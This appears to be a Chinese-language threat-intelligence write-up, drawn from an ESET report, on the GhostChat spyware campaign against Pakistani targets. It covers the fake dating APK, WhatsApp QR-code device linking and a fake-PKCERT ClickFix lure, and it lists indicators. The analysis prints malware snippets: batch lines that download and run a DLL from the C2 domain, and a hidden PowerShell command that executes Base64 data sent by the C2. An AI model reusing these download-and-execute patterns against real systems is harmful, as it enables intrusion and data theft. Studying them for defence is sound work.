# [APT] 巴基斯坦定向间谍行动GhostChat借正版交友图标诱开未知来源权限窃密及假国防部网页二维码诱导绑定WhatsApp关联设备案

* **攻击类型**：定向移动间谍软件侧载窃密、跨设备 WhatsApp 会话劫持（GhostPairing）与同源基础设施 ClickFix 桌面端载荷投递
* **活跃时间与地区**：2024 年 12 月 16 日（关联 C2 域名 `hitpak[.]org` 首次出现）— 2026 年 1 月 28 日（ESET 公开披露，其中恶意 APK 于 2025 年 9 月 11 日自巴基斯坦上传至 VirusTotal） · 巴基斯坦（定向针对巴基斯坦境内个人与疑似政军/国家基础设施关联目标） · 原文未披露具体感染规模或经济损失数据，样本内置 14 个巴基斯坦 `+92` 区号 WhatsApp 诱饵账号
* **涉事软件与样本**：
  * 恶意 Android 间谍应用：`GhostChat`（ESET 检出名 `Android/Spy.GhostChat.A`，文件名 `Live Chat.apk`，包名 `com.datingbatch.chatapp`，SHA-1 `B15B1F3F2227EBA4B69C85BDB638DF34B9D30B6A`，从未上架 Google Play）
  * 遭盗用图标的无关正版应用：`Dating Apps without payment`（Google Play 在架合法交友应用）
  * 关联 Windows 恶意样本与脚本：`file.dll`（ESET 检出名 `Win64/Agent.HEM`，SHA-1 `8B103D0AA37E5297143E21949471FD4F6B2ECBAA`，托管于 `https://foxy580.github[.]io/koko/file.dll`）；两份批处理脚本（从 `https://hitpak.org/notepad2[.]dll` 下载并执行 DLL）
  * 仿冒钓鱼网站与被劫持服务：假冒巴基斯坦国防部（Pakistan Ministry of Defence）社群网页（`buildthenations[.]info`）、假冒巴基斯坦计算机应急响应小组（PKCERT）预警网页（`https://buildthenations[.]info/PKCERT/pkcert.html`）、WhatsApp Web / Desktop 关联设备机制
  * C2 基础设施：`hitpak[.]org`（IP `188.114.96[.]10`，Cloudflare 托管，2024-12-16 首次发现）
  * 涉案高危权限与持久化机制：Android「安装未知来源应用」权限、开机广播 `BOOT_COMPLETED`、前台持久化服务（Foreground Persistence）、设备标识/通讯录与本地存储文件读取权限

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：恋爱交友与政府安全预警双线接触引流

* **行为序列与强迫交互**：
  1. **移动端 GhostChat 路线**：攻击者瞄准巴基斯坦境内目标开展恋爱交友话术（romance scam tactics）诱骗，盗用 Google Play 上合法交友应用 `Dating Apps without payment` 的应用图标制作空壳间谍应用 `GhostChat`（`Live Chat.apk`）。由于登录凭据与人物资料解锁码均硬编码在应用内且无服务端校验，ESET 推断攻击者将安装包与“专属访问口令/解锁码”一并预分发给目标，营造“私密专属交友通道”的假象。
  2. **网页端政府仿冒路线**：同一威胁行为体架设 `buildthenations[.]info` 域名，针对桌面端与移动端分别投放仿冒巴基斯坦官方机构的钓鱼页面——桌面端伪装为巴基斯坦计算机应急响应小组（PKCERT），移动端伪装为巴基斯坦国防部（Pakistan Ministry of Defence）官方社群入口。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 恋爱交友路径以能与特定“女性角色”一对一私密聊天作为诱饵，将应用内女性资料设为需凭专属口令解锁的状态，向目标制造“独家访问权限（exclusive access）”的心理诱导。
> * PKCERT 仿冒页面展示伪造的安全警报，声称存在影响巴基斯坦国家基础设施与政府网络的威胁，催促用户点击 `"Update"`（更新）按钮处理。

#### 阶段 2：诱导开启未知来源安装权限侧载、扫描关联二维码或执行 ClickFix 指令

* **行为序列与强迫交互**：
  1. **路径 A（GhostChat 侧载与权限授信）**：`GhostChat` 从未上架 Google Play，目标受诱导后必须在 Android 系统中手动开启「允许安装未知来源应用（permissions for installing apps from unknown sources）」权限并完成 `Live Chat.apk`（`com.datingbatch.chatapp`）侧载安装；应用首次启动即向用户索取多项设备与文件访问权限。
  2. **路径 B（假国防部网站 WhatsApp GhostPairing 扫码绑定）**：访问 `buildthenations[.]info` 上假冒巴基斯坦国防部社群页面的移动端目标，被页面话术引导使用手机端（Android 或 iPhone）打开 WhatsApp 扫描网页展示的二维码，其本质是触发 WhatsApp Web / Desktop 的「关联设备（link-to-device）」配对流程（ESET 称之为 GhostPairing，并指出其效果与 2023 年 GREF 组织利用 `BadBazaar` 静默自动关联 Signal 账户类似）。
  3. **路径 C（假 PKCERT 网站 ClickFix 桌面投递）**：桌面端访问 `https://buildthenations[.]info/PKCERT/pkcert.html` 并点击 `"Update"` 按钮后，页面弹出 ClickFix 操作指引，诱导受害者在本地计算机手动执行恶意下载与运行命令，从 `https://foxy580.github[.]io/koko/file.dll` 获取并加载 `file.dll`。
* **真实诱骗原话 / 界面文案**：

> **【界面按钮文案】**
> * `"Update"`（假冒 PKCERT 网页上的“更新”按钮，点击后展开 ClickFix 执行指令）
>
> **【原文转述话术】**
> * 假冒巴基斯坦国防部网页诱使受害者相信扫描页面二维码即可加入“巴基斯坦国防部官方社群/频道”，实则引导其将个人 WhatsApp 账户关联至攻击者控制的 WhatsApp Web 或桌面端。

#### 阶段 3：硬编码凭据登录与“锁定资料”交互掩护下的后台静默监控

* **行为序列与强迫交互**：
  1. **登录前即启动窃密**：只要受害者启动 `GhostChat` 并授予权限，甚至在尚未输入登录凭据之前，间谍模块已在后台静默启动并向 C2 服务器外传数据。
  2. **硬编码登录门面**：授权后页面弹出登录框，要求输入用户名与密码；应用代码内硬编码了用户名 `chat` 与密码 `12345`，不经过任何远程服务器校验。
  3. **14 个巴基斯坦本地号码“锁定”诱饵**：登录后界面展示 14 个带有照片、姓名与年龄的女性档案，全部标注为 `"Locked"`（已锁定）；点击任一档案均提示输入解锁码。这些解锁码同样硬编码在本地，各自绑定一个硬编码的巴基斯坦区号（`+92`）WhatsApp 电话号码，强化“本地真实个人”的可信度。受害者输入正确解锁码后，应用将其跳转至 WhatsApp 与对应 `+92` 号码（推测由攻击者控制）发起对话，借此延长受害者在端侧交互并留存恶意应用的时间。
* **真实诱骗原话 / 界面文案**：

> **【应用内硬编码凭据与界面状态标签】**
> * 登录凭据：用户名 `chat`、密码 `12345`
> * 资料卡片状态标签：`"Locked"`（已锁定，点击后弹窗要求输入解锁码方可发起聊天）

![阶段 3 实景（报告原图）：GhostChat 攻击流程总览（含未上架侧载、权限授予、后台初始/周期窃密及硬编码凭据与+92 WhatsApp号码交互链）](../../../../assets/report_screenshots/p1_perm/www-eset-com-b12e9fe6ed_97f49750.png)

#### 阶段 4：全量文件/通讯录持续收割、WhatsApp 会话同步与远控执行

* **行为序列与强迫交互**：
  1. **移动端持续间谍窃密（GhostChat）**：
     * 首次外传：收集设备 ID、以 `.txt` 文件形式保存于应用缓存中的通讯录列表，以及设备存储中的图片、PDF、Word、Excel、PowerPoint 与 Open XML 文档，通过 HTTPS 回传至 C2 服务器。
     * 长期驻留与增量监控：注册 `BOOT_COMPLETED` 开机广播并运行前台持久化服务；设置内容观察者（content observer）实时监控新生成的图片并立即上传；同时调度每 5 分钟执行一次的周期性任务，扫描新增文档并持续外传。
  2. **WhatsApp 账户全面接管（GhostPairing）**：受害者扫描假国防部网页二维码后，攻击者端侧立即获得与号主同等级别的账户可见性与控制权，可同步读取全部历史聊天记录、实时消息与联系人列表。大约两小时内，WhatsApp 会向受害者手机发送一条关于“账户已关联到另一台设备”的系统通知。
  3. **桌面端远控执行（`file.dll`）**：`file.dll` 加载后请求 `https://hitpak[.]org/page.php?tynor=<ComputerName>sss<Username>` 上报主机名与用户名，随后进入无限循环，每 5 分钟轮询一次 C2 并以隐藏窗口、绕过执行策略的方式解码执行服务端下发的 Base64 编码 PowerShell 指令。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段施害方主动发送的新增文字或话术。

---

### 真实样本静态逆向与代码对抗特征

* **GhostChat 硬编码凭据与伪装设计**：应用缺乏正版交友软件 `Dating Apps without payment` 的任何社交服务端功能，仅复用其图标，并在客户端本地硬编码登录账密（`chat` / `12345`）、14 组女性角色信息（照片、姓名、年龄）、对应的解锁码与不可远程修改的巴基斯坦 `+92` WhatsApp 号码。
* **Android 持久化与增量监听机制**：注册 `BOOT_COMPLETED`（MITRE ATT&CK Mobile `T1398`）及前台持久化服务（`T1541`）；利用 `ContentObserver` 监听媒体库新建图片事件，配合每 5 分钟触发的定时扫描器收集设备 ID、缓存 `.txt` 通讯录及常见办公文档并经 HTTPS 上传至 C2（`hitpak[.]org`）。
* **关联批处理脚本载荷投递片段**：
```bat
echo powershell -Command "Invoke-WebRequest -Uri 'https://hitpak[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
echo timeout /t 10
echo rundll32.exe "%TEMP%\notepad2.dll",notepad
```
* **关联 Windows 后门 `file.dll`（`Win64/Agent.HEM`）通信与执行逻辑**：
  * 初始信标将受感染主机的计算机名与用户名拼接后发送至 `https://hitpak[.]org/page.php?tynor=<ComputerName>sss<Username>`；若获取失败则回退使用占位符 `UPC`（unknown PC）与 `UnUsr`（unknown user）。
  * 每 5 分钟向 C2 发起一次 HTTPS 请求，将返回的 Base64 数据按如下命令静默解码执行：
```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<data_from_C&C>')) | Invoke-Expression"
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Love? Actually: GhostChat Fake Dating App Spyware & Fake Ministry of Defence WhatsApp QR-Linking in Pakistan - ESET](https://www.eset.com/blog/en/research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan)
* [Fake dating app used as lure in spyware campaign targeting Pakistan - ESET Newsroom](https://www.eset.com/us/about/newsroom/research/eset-research-fake-dating-app-spyware-campaign-pakistan)
